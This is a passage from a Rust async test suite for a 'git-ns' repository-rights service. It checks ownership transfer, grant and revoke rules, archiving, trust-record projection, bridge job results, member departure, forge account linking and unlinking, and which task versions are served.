        ..GitNsConfig::default()
    })
    .await;
    let res = active_repo(&f).await;
    let not_owner = send(
        &f.vtc.state,
        &f.carol,
        "repo/transfer",
        json!({ "resource": res, "to": f.bob.did }),
    )
    .await;
    assert_eq!(code(&not_owner), "git-ns/repo/transfer:notOwner");
    let selfie = send(
        &f.vtc.state,
        &f.bob,
        "repo/transfer",
        json!({ "resource": res, "to": f.bob.did }),
    )
    .await;
    assert_eq!(code(&selfie), "git-ns/repo/transfer:selfTransfer");
    let body = ok(&send(
        &f.vtc.state,
        &f.bob,
        "repo/transfer",
        json!({ "resource": res, "to": f.carol.did }),
    )
    .await);
    assert_eq!(body["repo"]["owners"], json!([f.carol.did]));
}

#[tokio::test]
async fn revoke_rules_3_and_4_keep_an_owner_and_an_admin() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    let out = send(
        &f.vtc.state,
        &f.admin,
        "right/revoke",
        json!({ "subject": f.bob.did, "right": "git.repo.own", "resource": res }),
    )
    .await;
    assert_eq!(code(&out), "git-ns:lastOwner");
    let out = send(
        &f.vtc.state,
        &f.admin,
        "right/revoke",
        json!({ "subject": f.admin.did, "right": "git.ns.admin", "resource": "github.com/acme" }),
    )
    .await;
    assert_eq!(code(&out), "git-ns:lastAdmin", "resignations too");
    let out = send(
        &f.vtc.state,
        &f.admin,
        "right/revoke",
        json!({ "subject": f.carol.did, "right": "git.commit.sign", "resource": res }),
    )
    .await;
    assert_eq!(code(&out), "git-ns/right/revoke:notGranted");
}

#[tokio::test]
async fn revoke_is_open_to_the_subject_and_closed_to_bystanders() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    ok(&grant(&f, &f.bob, &f.carol.did, "git.commit.sign", &res).await);
    let bystander = send(
        &f.vtc.state,
        &f.stranger,
        "right/revoke",
        json!({ "subject": f.carol.did, "right": "git.commit.sign", "resource": res }),
    )
    .await;
    assert_eq!(code(&bystander), "permissionDenied");
    let body = ok(&send(
        &f.vtc.state,
        &f.carol,
        "right/revoke",
        json!({ "subject": f.carol.did, "right": "git.commit.sign", "resource": res }),
    )
    .await);
    assert_eq!(body["revoked"]["subject"], json!(f.carol.did));
}

#[tokio::test]
async fn archive_revokes_every_commit_right_and_is_idempotent() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    ok(&grant(&f, &f.bob, &f.carol.did, "git.commit.sign", &res).await);
    let body = ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/archive",
        json!({ "resource": res }),
    )
    .await);
    assert_eq!(body["repo"]["state"], "archived");
    assert_eq!(body["rightsRevoked"], 1);
    let body = ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/archive",
        json!({ "resource": res }),
    )
    .await);
    assert_eq!(body["rightsRevoked"], 0);

    // The owner record is kept; no commit right is published for it.
    let view = projection::ProjectionView::load(&f.vtc.state)
        .await
        .unwrap();
    let want = projection::desired(&view, super::ops::now());
    assert!(want.contains_key(&projection::tuple_key(&f.bob.did, "git.repo.own", &res)));
    assert!(!want.contains_key(&projection::tuple_key(&f.bob.did, "git.commit.sign", &res)));
}

// ── view ────────────────────────────────────────────────────────────────────

#[tokio::test]
async fn view_shows_reasons_only_to_those_who_govern_the_resource() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "right/grant",
        json!({ "subject": f.carol.did, "right": "git.commit.sign", "resource": res, "reason": "1.0 push" }),
    )
    .await);

    // Carol sees her own right, without its reason.
    let carol = ok(&send(&f.vtc.state, &f.carol, "view", json!({})).await);
    let rights = carol["rights"].as_array().unwrap();
    assert_eq!(rights.len(), 1);
    assert!(rights[0].get("reason").is_none());
    assert_eq!(carol["repos"][0]["owners"], json!([f.bob.did]));

    // Bob owns the repository: every right on it, reasons included.
    let bob = ok(&send(&f.vtc.state, &f.bob, "view", json!({ "resource": res })).await);
    let reasons: Vec<&Value> = bob["rights"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|r| r.get("reason"))
        .collect();
    assert_eq!(reasons, vec![&json!("1.0 push")]);

    // A non-member is refused.
    let out = send(&f.vtc.state, &f.stranger, "view", json!({})).await;
    assert_eq!(code(&out), "permissionDenied");
}

// ── the projection ──────────────────────────────────────────────────────────

#[tokio::test]
async fn the_projection_publishes_implied_commit_rights_and_never_a_reason() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "right/grant",
        json!({ "subject": f.carol.did, "right": "git.repo.maintain", "resource": res, "reason": "secret" }),
    )
    .await);
    let registry = MockRegistryClient::new();
    let mut backoff = Backoff::default();
    let report = projection::reconcile(&f.vtc.state, &registry, TEST_VTC_DID, &mut backoff)
        .await
        .unwrap();
    assert_eq!(report.failed, 0);
    let records = registry.trust_records().await;
    let has = |e: &str, a: &str, r: &str| records.contains_key(&projection::tuple_key(e, a, r));
    // ns.admin → commit.sign on the namespace (trust-tasks-tf#623).
    assert!(has(&f.admin.did, "git.ns.admin", "github.com/acme"));
    assert!(has(&f.admin.did, "git.commit.sign", "github.com/acme"));
    // own and maintain → commit.sign on the repository.
    assert!(has(&f.bob.did, "git.repo.own", &res));
    assert!(has(&f.bob.did, "git.commit.sign", &res));
    assert!(has(&f.carol.did, "git.repo.maintain", &res));
    assert!(has(&f.carol.did, "git.commit.sign", &res));
    // Implied rights other than commit.sign are never records.
    assert!(!has(&f.admin.did, "git.repo.own", &res));
    for record in records.values() {
        assert_eq!(record["authority_id"], TEST_VTC_DID);
        assert_eq!(record["record_type"], "authorization");
        assert!(record["context"].get("reason").is_none());
        assert!(!record.to_string().contains("secret"));
    }

    // A second pass changes nothing; a revoke withdraws the tuples.
    let again = projection::reconcile(&f.vtc.state, &registry, TEST_VTC_DID, &mut backoff)
        .await
        .unwrap();
    assert_eq!((again.put, again.deleted), (0, 0));
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "right/revoke",
        json!({ "subject": f.carol.did, "right": "git.repo.maintain", "resource": res }),
    )
    .await);
    let after = projection::reconcile(&f.vtc.state, &registry, TEST_VTC_DID, &mut backoff)
        .await
        .unwrap();
    assert_eq!(after.deleted, 2);
    let records = registry.trust_records().await;
    assert!(!records.contains_key(&projection::tuple_key(
        &f.carol.did,
        "git.commit.sign",
        &res
    )));
}

#[tokio::test]
async fn a_rename_withdraws_the_old_name_before_publishing_the_new() {
    let f = fixture().await;
    // A bridge-mode namespace, bound through the bridge.
    let body = ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "bridge" }),
    )
    .await);
    let ns = body["namespace"]["id"].as_str().unwrap().to_string();
    let job = f.bridge.jobs.lock().unwrap()[0].1["jobId"].clone();
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({ "namespace": ns, "event": { "type": "bindCompleted", "jobId": job, "ownerId": "1", "kind": "organization" } }),
    )
    .await);
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/adopt",
        json!({ "resource": "github.com/acme/widgets", "owners": [f.bob.did] }),
    )
    .await);
    // The inspection result gives the repository its forge id.
    let inspect = super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
        .await
        .unwrap()
        .into_iter()
        .find(|j| j.kind == super::bridge::JobKind::Inspect)
        .unwrap();
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/result",
        json!({
            "jobId": inspect.job_id, "outcome": "succeeded",
            "repo": { "resource": "github.com/acme/widgets", "forgeId": "812736451" },
            "steps": [
                { "step": "workflow", "outcome": "unchanged" },
                { "step": "keyring", "outcome": "unchanged" },
                { "step": "variables", "outcome": "unchanged" },
                { "step": "requiredCheck", "outcome": "unchanged" }
            ],
        }),
    )
    .await);

    let registry = MockRegistryClient::new();
    let mut backoff = Backoff::default();
    projection::reconcile(&f.vtc.state, &registry, TEST_VTC_DID, &mut backoff)
        .await
        .unwrap();
    let old = projection::tuple_key(&f.bob.did, "git.commit.sign", "github.com/acme/widgets");
    assert!(registry.trust_records().await.contains_key(&old));

    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({ "namespace": ns, "event": { "type": "repoRenamed", "forgeId": "812736451", "from": "github.com/acme/widgets", "to": "github.com/acme/widgets-core" } }),
    )
    .await);

    // The old name's withdrawal fails: nothing is published for the new name.
    registry
        .fail_next_trust_record(crate::registry::RegistryError::Transient("down".into()))
        .await;
    let held = projection::reconcile(&f.vtc.state, &registry, TEST_VTC_DID, &mut backoff)
        .await
        .unwrap();
    assert!(held.held_back > 0);
    let new = projection::tuple_key(
        &f.bob.did,
        "git.commit.sign",
        "github.com/acme/widgets-core",
    );
    assert!(!registry.trust_records().await.contains_key(&new));

    // Once withdrawn, the new name is published; the old stays gone.
    let mut backoff = Backoff::default();
    projection::reconcile(&f.vtc.state, &registry, TEST_VTC_DID, &mut backoff)
        .await
        .unwrap();
    let records = registry.trust_records().await;
    assert!(records.contains_key(&new));
    assert!(!records.contains_key(&old));
}

// ── bridge results ──────────────────────────────────────────────────────────

#[tokio::test]
async fn a_result_for_a_job_never_sent_is_unknown_and_only_the_bridge_reports() {
    let f = fixture().await;
    let out = send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/result",
        json!({ "jobId": "job_nope", "outcome": "succeeded" }),
    )
    .await;
    assert_eq!(code(&out), "git-ns/bridge/result:unknownJob");
}

#[tokio::test]
async fn create_in_a_bridge_organisation_activates_on_the_result() {
    let f = fixture().await;
    let body = ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "bridge" }),
    )
    .await);
    let ns = body["namespace"]["id"].as_str().unwrap().to_string();
    let job = f.bridge.jobs.lock().unwrap()[0].1["jobId"].clone();
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({ "namespace": ns, "event": { "type": "bindCompleted", "jobId": job, "ownerId": "1", "kind": "organization" } }),
    )
    .await);
    let out = ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/create",
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public", "owners": [f.bob.did] }),
    )
    .await);
    assert_eq!(out["repo"]["state"], "pendingCreate");
    assert!(out.get("manualSteps").is_none() || out["manualSteps"] == json!([]));

    // The queued job is sent by the projector's dispatch.
    super::bridge::dispatch_due(&f.vtc.state).await.unwrap();
    let create = super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
        .await
        .unwrap()
        .into_iter()
        .find(|j| j.kind == super::bridge::JobKind::CreateRepo)
        .unwrap();
    assert_eq!(create.state, super::bridge::JobState::Accepted);

    // A stranger cannot report on it.
    let forged = send(
        &f.vtc.state,
        &f.stranger,
        "bridge/result",
        json!({ "jobId": create.job_id, "outcome": "succeeded" }),
    )
    .await;
    assert_eq!(code(&forged), "permissionDenied");

    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/result",
        json!({
            "jobId": create.job_id, "outcome": "succeeded",
            "repo": { "resource": "github.com/acme/gadgets", "forgeId": "812736990" },
            "steps": [
                { "step": "create", "outcome": "applied" },
                { "step": "workflow", "outcome": "applied" },
                { "step": "keyring", "outcome": "applied" },
                { "step": "variables", "outcome": "applied" },
                { "step": "requiredCheck", "outcome": "applied" }
            ],
        }),
    )
    .await);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at("github.com/acme/gadgets").unwrap();
    assert_eq!(repo.state, RepoState::Active);
    assert_eq!(repo.forge_id.as_deref(), Some("812736990"));
    assert!(repo.bootstrap.required_check);
}

// ── lifecycle ───────────────────────────────────────────────────────────────

#[tokio::test]
async fn a_departed_members_rights_go_and_their_sole_repository_is_orphaned() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    ok(&grant(&f, &f.bob, &f.carol.did, "git.commit.sign", &res).await);
    // Bob leaves: his ACL row goes, as removal does.
    crate::acl::delete_acl_entry(&f.vtc.state.acl_ks, &f.bob.did)
        .await
        .unwrap();
    assert!(super::lifecycle::sweep(&f.vtc.state).await.unwrap());
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at(&res).unwrap();
    assert_eq!(repo.state, RepoState::Orphaned);
    let rows = snap.rows(&Scope::Repo(repo.id.clone()));
    assert!(rows.iter().all(|r| r.subject != f.bob.did));
    // The grant Bob issued stays, listed for review.
    assert!(rows.iter().any(|r| r.subject == f.carol.did));
    let departed = super::lifecycle::issued_by_departed(&f.vtc.state)
        .await
        .unwrap();
    assert_eq!(departed.get(&f.bob.did).map(Vec::len), Some(1));

    // A namespace admin names a new owner; the repository is active again.
    ok(&grant(&f, &f.admin, &f.carol.did, "git.repo.own", &res).await);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert_eq!(snap.repo_at(&res).unwrap().state, RepoState::Active);
}

#[tokio::test]
async fn a_lapsed_right_is_withdrawn_and_recorded() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    // Write an already-lapsed row directly: the grant task refuses one.
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let scope = Scope::Repo(snap.repo_at(&res).unwrap().id.clone());
    let mut set = store::get_rights(&f.vtc.state.git_ns, &scope)
        .await
        .unwrap();
    let mut row = set.rows[0].clone();
    row.subject = f.carol.did.clone();
    row.right = super::model::Right::CommitSign;
    row.expires_at = Some(vti_rooms::clock::parse_rfc3339("2020-01-01T00:00:00Z").unwrap());
    set.rows.push(row);
    store::put_rights(&f.vtc.state.git_ns, &scope, &set)
        .await
        .unwrap();
    let view = projection::ProjectionView::load(&f.vtc.state)
        .await
        .unwrap();
    assert!(
        !projection::desired(&view, super::ops::now()).contains_key(&projection::tuple_key(
            &f.carol.did,
            "git.commit.sign",
            &res
        )),
        "a lapsed right is never published, sweep or no sweep"
    );
    assert!(super::lifecycle::sweep_expiry(&f.vtc.state).await.unwrap());
    let set = store::get_rights(&f.vtc.state.git_ns, &scope)
        .await
        .unwrap();
    assert!(set.rows.iter().all(|r| r.subject != f.carol.did));
}

// ── account links ───────────────────────────────────────────────────────────

#[tokio::test]
async fn account_link_needs_a_bridge_namespace_and_status_answers_only_its_owner() {
    let f = fixture().await;
    let out = send(
        &f.vtc.state,
        &f.bob,
        "account/link",
        json!({ "forge": "github.com" }),
    )
    .await;
    assert_eq!(code(&out), "git-ns/account/link:unsupportedForge");

    let body = ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "bridge" }),
    )
    .await);
    let ns = body["namespace"]["id"].as_str().unwrap().to_string();
    let job = f.bridge.jobs.lock().unwrap()[0].1["jobId"].clone();
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({ "namespace": ns, "event": { "type": "bindCompleted", "jobId": job, "ownerId": "1", "kind": "organization" } }),
    )
    .await);

    let link = ok(&send(
        &f.vtc.state,
        &f.bob,
        "account/link",
        json!({ "forge": "github.com" }),
    )
    .await);
    let link_id = link["linkId"].as_str().unwrap().to_string();
    let status = ok(&send(
        &f.vtc.state,
        &f.bob,
        "account/link-status",
        json!({ "linkId": link_id }),
    )
    .await);
    assert_eq!(status["state"], "pending");
    let other = send(
        &f.vtc.state,
        &f.carol,
        "account/link-status",
        json!({ "linkId": link_id }),
    )
    .await;
    assert_eq!(code(&other), "git-ns/account/link-status:unknownLink");

    // The bridge reports the link; the account is recorded on Bob.
    let link_job = f.bridge.jobs.lock().unwrap()[1].1["jobId"].clone();
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({ "namespace": ns, "event": { "type": "accountLinked", "jobId": link_job, "account": { "forge": "github.com", "id": "9120045", "login": "bob-builds" } } }),
    )
    .await);
    let status = ok(&send(
        &f.vtc.state,
        &f.bob,
        "account/link-status",
        json!({ "linkId": link_id }),
    )
    .await);
    assert_eq!(status["state"], "linked");
    assert_eq!(status["account"]["id"], "9120045");
    let accounts = super::bridge::linked_accounts(&f.vtc.state).await.unwrap();
    assert_eq!(accounts[&f.bob.did]["github.com"].login, "bob-builds");
}

// ── git-ns/account/unlink ───────────────────────────────────────────────────

/// The `projectRoles` jobs queued for `repo` since `before`.
async fn new_role_jobs(
    f: &Fixture,
    before: &std::collections::BTreeSet<String>,
    repo: &str,
) -> Vec<super::bridge::BridgeJob> {
    super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
        .await
        .unwrap()
        .into_iter()
        .filter(|j| {
            !before.contains(&j.job_id)
                && j.kind == super::bridge::JobKind::ProjectRoles
                && j.payload["repo"] == repo
        })
        .collect()
}

async fn job_ids(f: &Fixture) -> std::collections::BTreeSet<String> {
    super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
        .await
        .unwrap()
        .into_iter()
        .map(|j| j.job_id)
        .collect()
}

/// git-ns/account/unlink/0.1 *Request*: the binding goes, the next
/// projection no longer lists the account — so the bridge withdraws the
/// roles it gave — and `removeAccounts` is never used for it.
#[tokio::test]
async fn unlinking_drops_the_account_from_the_projection_and_only_that() {
    const WIDGETS: &str = "github.com/acme/widgets";
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    adopt_with_forge_id(&f, WIDGETS, "812").await;
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "right/grant",
        json!({ "subject": f.carol.did, "right": "git.repo.maintain", "resource": WIDGETS }),
    )
    .await);
    let before = job_ids(&f).await;
    link_account(&f, &ns, &f.bob, "9120045", "bob-builds").await;
    link_account(&f, &ns, &f.carol, "5550001", "carol-c").await;
    super::bridge::project_roles(&f.vtc.state, false)
        .await
        .unwrap();
    let linked = new_role_jobs(&f, &before, WIDGETS).await;
    assert!(
        linked
            .iter()
            .any(|j| j.payload["desiredRoles"].to_string().contains("9120045")),
        "{linked:?}"
    );

    // The guard: an account id that is not the one linked refuses, and
    // changes nothing.
    let out = send(
        &f.vtc.state,
        &f.bob,
        "account/unlink",
        json!({ "forge": "github.com", "accountId": "1" }),
    )
    .await;
    assert_eq!(code(&out), "git-ns/account/unlink:notLinked");
    let accounts = super::bridge::linked_accounts(&f.vtc.state).await.unwrap();
    assert_eq!(accounts[&f.bob.did]["github.com"].id, "9120045");

    let before = job_ids(&f).await;
    let body = ok(&send(
        &f.vtc.state,
        &f.bob,
        "account/unlink",
        json!({ "forge": "github.com", "accountId": "9120045" }),
    )
    .await);
    assert_eq!(
        body["unlinked"],
        json!({ "forge": "github.com", "id": "9120045", "login": "bob-builds" })
    );
    assert!(body["unlinkedAt"].is_string());
    let accounts = super::bridge::linked_accounts(&f.vtc.state).await.unwrap();
    assert!(!accounts.contains_key(&f.bob.did), "{accounts:?}");
    assert_eq!(accounts[&f.carol.did]["github.com"].login, "carol-c");
    let bob = crate::members::get_member(&f.vtc.state.members_ks, &f.bob.did)
        .await
        .unwrap()
        .unwrap();
    assert!(
        bob.extensions.get("forges").is_none(),
        "{:?}",
        bob.extensions
    );

    // Queued at once, not at the next pass: the repository's complete
    // desired roles, Carol still in them, Bob not, and no removeAccounts.
    let after = new_role_jobs(&f, &before, WIDGETS).await;
    assert_eq!(after.len(), 1, "{after:?}");
    let roles = after[0].payload["desiredRoles"].to_string();
    assert!(
        !roles.contains("9120045") && roles.contains("5550001"),
        "{roles}"
    );
    assert!(after[0].payload.get("removeAccounts").is_none());
    // Bob's rights are untouched.
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at(WIDGETS).unwrap();
    assert!(
        snap.rows(&Scope::Repo(repo.id.clone()))
            .iter()
            .any(|r| r.subject == f.bob.did)
    );

    // Audited (item 6): the member and the forge, never the account.
    let mut rows = Vec::new();
    for (_, v) in f
        .vtc
        .state
        .audit_ks
        .prefix_iter_raw(Vec::new())
        .await
        .unwrap()
    {
        let env: vtc_audit::AuditEnvelope = serde_json::from_slice(&v).unwrap();
        if let vtc_audit::AuditEvent::GitNsOperation(d) = env.event
            && d.action == "gitNs.account.unlinked"
        {
            assert_eq!(d.detail.as_deref(), Some("github.com"));
            rows.push(String::from_utf8_lossy(&v).into_owned());
        }
    }
    assert!(!rows.is_empty());
    for r in &rows {
        assert!(!r.contains("9120045") && !r.contains("bob-builds"), "{r}");
    }

    // Nothing left to unlink; others' accounts are not the caller's.
    let out = send(
        &f.vtc.state,
        &f.bob,
        "account/unlink",
        json!({ "forge": "github.com" }),
    )
    .await;
    assert_eq!(code(&out), "git-ns/account/unlink:notLinked");
    let out = send(
        &f.vtc.state,
        &f.admin,
        "account/unlink",
        json!({ "forge": "github.com", "accountId": "5550001" }),
    )
    .await;
    assert_eq!(code(&out), "git-ns/account/unlink:notLinked");
    assert!(
        super::bridge::linked_accounts(&f.vtc.state)
            .await
            .unwrap()
            .contains_key(&f.carol.did)
    );
    // Someone with no link — a non-member here — learns only that.
    let out = send(
        &f.vtc.state,
        &f.stranger,
        "account/unlink",
        json!({ "forge": "github.com" }),
    )
    .await;
    assert_eq!(code(&out), "git-ns/account/unlink:notLinked");
}

/// A binding on a forge with no bridge-mode namespace any more — unbound
/// since it was linked — is still the member's to remove.
#[tokio::test]
async fn an_account_on_a_forge_with_no_bridge_can_still_be_unlinked() {
    let f = fixture().await;
    crate::members::storage::edit_member(&f.vtc.state.members_ks, &f.bob.did, |m| {
        m.extensions = json!({
            "org": "acme",
            "forges": { "codeberg.org": { "id": "77", "login": "bob-cb", "linkedAt": "2026-09-23T10:00:00Z" } },
        });
        true
    })
    .await
    .unwrap();
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "account/unlink",
        json!({ "forge": "codeberg.org" }),
    )
    .await);
    let bob = crate::members::get_member(&f.vtc.state.members_ks, &f.bob.did)
        .await
        .unwrap()
        .unwrap();
    // Only the binding goes; the rest of the member's extensions stay.
    assert_eq!(bob.extensions, json!({ "org": "acme" }));
}

// ── one account, one member ────────────────────────────────────────────────

/// git-ns/account/link *Request* item 4: an account already linked to a
/// member is refused to another, and the attempt ends `failed`.
#[tokio::test]
async fn a_forge_account_already_linked_to_a_member_cannot_be_linked_to_another() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    link_account(&f, &ns, &f.bob, "9120045", "bob-builds").await;
    let id = link(&f, &f.carol).await;
    let job = f.bridge.jobs.lock().unwrap().last().unwrap().1["jobId"].clone();
    ok(&event(
        &f,
        &ns,
        json!({ "type": "accountLinked", "jobId": job, "account": { "forge": "github.com", "id": "9120045", "login": "renamed" } }),
    )
    .await);
    assert_eq!(link_state(&f, &f.carol, id).await, "failed");
    let accounts = super::bridge::linked_accounts(&f.vtc.state).await.unwrap();
    assert_eq!(accounts[&f.bob.did]["github.com"].login, "bob-builds");
    assert!(!accounts.contains_key(&f.carol.did));

    // Still Bob's while his access has lapsed: not projected, not adoptable,
    // but not anyone else's to take either.
    crate::acl::delete_acl_entry(&f.vtc.state.acl_ks, &f.bob.did)
        .await
        .unwrap();
    assert!(
        !super::bridge::linked_accounts(&f.vtc.state)
            .await
            .unwrap()
            .contains_key(&f.bob.did),
        "a lapsed member's account projects nothing"
    );
    let id = link(&f, &f.carol).await;
    let job = f.bridge.jobs.lock().unwrap().last().unwrap().1["jobId"].clone();
    ok(&event(
        &f,
        &ns,
        json!({ "type": "accountLinked", "jobId": job, "account": { "forge": "github.com", "id": "9120045", "login": "bob-builds" } }),
    )
    .await);
    assert_eq!(link_state(&f, &f.carol, id).await, "failed");
    // The console's read says whose account it is and that they are not
    // current, so it offers no adoption for it.
    let list = ok(&send(&f.vtc.state, &f.admin, "account/list", json!({})).await);
    let row = list["accounts"]
        .as_array()
        .unwrap()
        .iter()
        .find(|a| a["member"] == json!(f.bob.did))
        .unwrap();
    assert_eq!(row["memberCurrent"], false);

    // And Bob may still unlink it himself — after which it is no longer
    // his, and a current member who proves control of it may link it.
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "account/unlink",
        json!({ "forge": "github.com", "accountId": "9120045" }),
    )
    .await);
    link_account(&f, &ns, &f.carol, "9120045", "bob-builds").await;
    let accounts = super::bridge::linked_accounts(&f.vtc.state).await.unwrap();
    assert_eq!(accounts[&f.carol.did]["github.com"].id, "9120045");
}

/// A member who held no right still loses their linked accounts when they
/// leave: the departure pass for links does not depend on the one for rights.
#[tokio::test]
async fn a_departed_member_with_no_rights_loses_their_linked_accounts() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    link_account(&f, &ns, &f.carol, "5550001", "carol-c").await;
    crate::members::storage::edit_member(&f.vtc.state.members_ks, &f.carol.did, |m| {
        m.removed_at = Some(std::time::SystemTime::now());
        true
    })
    .await
    .unwrap();
    assert!(super::lifecycle::sweep(&f.vtc.state).await.unwrap());
    let carol = crate::members::get_member(&f.vtc.state.members_ks, &f.carol.did)
        .await
        .unwrap()
        .unwrap();
    assert!(
        carol.extensions.get("forges").is_none(),
        "{:?}",
        carol.extensions
    );
}

// ── the dispatcher ──────────────────────────────────────────────────────────

#[test]
fn every_git_ns_task_is_served() {
    let served = super::tasks::served_uris();
    for task in [
        "namespace/bind",
        "namespace/unbind",
        "repo/create",
        "repo/adopt",
        "repo/transfer",
        "repo/archive",
        "right/grant",
        "right/revoke",
        "view",
        "account/link",
        "account/link-status",
        "account/unlink",
        "bridge/result",
        "bridge/event",
        "drift/resolve",
        "roles/reproject",
    ] {
        assert!(served.contains(&uri(task).as_str()), "{task} is not served");
    }
    assert!(served.contains(&RESEAT_URI), "reseat 0.5 is not served");
    // The versions trust-tasks-tf #1544 superseded are still answered
    // (`tasks::superseded`), and nothing older.
    for (task, old) in SUPERSEDED {
        assert!(
            served.contains(&format!("{URI}/{task}/{old}").as_str()),
            "{task} {old} is not served"
        );
    }
    for (task, old) in [
        ("namespace/bind", "0.1"),
        ("namespace/reseat", "0.3"),
        ("repo/adopt", "0.1"),
        ("repo/create", "0.3"),
        ("drift/resolve", "0.1"),
        ("drift/resolve", "0.3"),
        ("view", "0.1"),
        ("view", "0.2"),
        ("view", "0.4"),
        ("view", "0.5"),
        ("roles/reproject", "0.1"),
    ] {
        assert!(
            !served.contains(&format!("{URI}/{task}/{old}").as_str()),
            "{task} {old} is still served"
        );
    }
    // The bridge's own tasks too: `vgi-bridge` sends nothing older than
    // event 0.6 and result 0.2 since v0.31.0.
    for v in ["0.1", "0.2", "0.3", "0.4", "0.5"] {
        assert!(
            !served.contains(&format!("{URI}/bridge/event/{v}").as_str()),
            "bridge/event {v} is still served"
        );
    }
    assert!(!served.contains(&format!("{URI}/bridge/result/0.1").as_str()));
    assert!(served.contains(&uri("roles/reproject").as_str()));
    // `bridge/job` is the VTC's to send, never to serve.
    assert!(!served.contains(&uri("bridge/job").as_str()));
    // Grant and revoke are served at 0.5 and 0.4 only: an older version would
    // skip fixed rule 7 and the `breakGlass` flag on the records it answers.
    for task in ["right/grant", "right/revoke"] {
        for old in ["0.1", "0.2", "0.3"] {
            assert!(
                !served.contains(&format!("{URI}/{task}/{old}").as_str()),
                "{task} {old} is still served"
            );
        }
    }
}

/// Each task trust-tasks-tf #1544 gave a new version, at the version before
/// it, which the VTC still answers.
const SUPERSEDED: [(&str, &str); 19] = [
    ("namespace/list", "0.2"),
    ("repo/list", "0.2"),
    ("account/list", "0.2"),
    ("right/break-glass", "0.2"),
    ("right/ratify", "0.2"),
    ("repo/adopt", "0.3"),
    ("repo/transfer", "0.3"),
    ("repo/archive", "0.3"),
    ("right/list", "0.3"),
    ("right/issued-by-departed", "0.3"),
    ("projection/show", "0.3"),
    ("activity/list", "0.3"),
    ("right/grant", "0.4"),
    ("right/revoke", "0.4"),
    ("repo/create", "0.4"),
    ("drift/resolve", "0.4"),
    ("namespace/reseat", "0.4"),
    ("bridge/job/list", "0.4"),
    ("view", "0.6"),
];

/// An ML-DSA-87 member: their DID, 3,552 characters, fits `git-ns/_shared/0.7`
/// and not the 2,048 the versions before it admitted (trust-tasks-tf #1544).
async fn pq_member(f: &Fixture) -> String {
    let did = ml_dsa_87_did_key();
    seed_acl(&f.vtc.state, &did, VtcRole::Member).await;
    did
}

#[tokio::test]
async fn an_ml_dsa_87_subject_is_granted_at_grant_0_5() {
    let f = fixture().await;
    bind_manual(&f).await;
    let did = pq_member(&f).await;
    let out = grant(&f, &f.admin, &did, "git.commit.sign", "github.com/acme").await;
    assert_eq!(ok(&out)["right"]["subject"], did);
}

#[tokio::test]
async fn an_ml_dsa_87_subject_is_refused_at_grant_0_4() {
    let f = fixture().await;
    bind_manual(&f).await;
    let did = pq_member(&f).await;
    let out = send_v(
        &f.vtc.state,
        &f.admin,
        &format!("{URI}/right/grant/0.4"),
        json!({ "subject": did, "right": "git.commit.sign", "resource": "github.com/acme" }),
    )
    .await;
    assert_eq!(code(&out), "malformedRequest");
    // Nothing was recorded: the grant is answered at 0.5 as new.
    let out = grant(&f, &f.admin, &did, "git.commit.sign", "github.com/acme").await;
    ok(&out);
}

#[tokio::test]
async fn grant_0_4_is_still_answered_at_0_4() {
    let f = fixture().await;
    bind_manual(&f).await;
    let out = send_v(
        &f.vtc.state,
        &f.admin,
        &format!("{URI}/right/grant/0.4"),
        json!({ "subject": f.bob.did, "right": "git.commit.sign", "resource": "github.com/acme" }),
    )
    .await;
    assert_eq!(ok(&out)["right"]["subject"], f.bob.did);
    let doc: Value = serde_json::from_slice(&out.body).unwrap();
    assert_eq!(doc["type"], format!("{URI}/right/grant/0.4#response"));
}

/// `git-ns/view/0.6` answers a view naming only short DIDs, and refuses one
/// naming an ML-DSA-87 member's as `unsupportedVersion`, pointing at 0.7 —
/// never an answer its schema does not admit.
#[tokio::test]
async fn view_0_6_refuses_an_answer_it_cannot_carry() {
    let f = fixture().await;
    bind_manual(&f).await;
    let admin_view = json!({ "scope": "administrator" });
    let old = format!("{URI}/view/0.6");
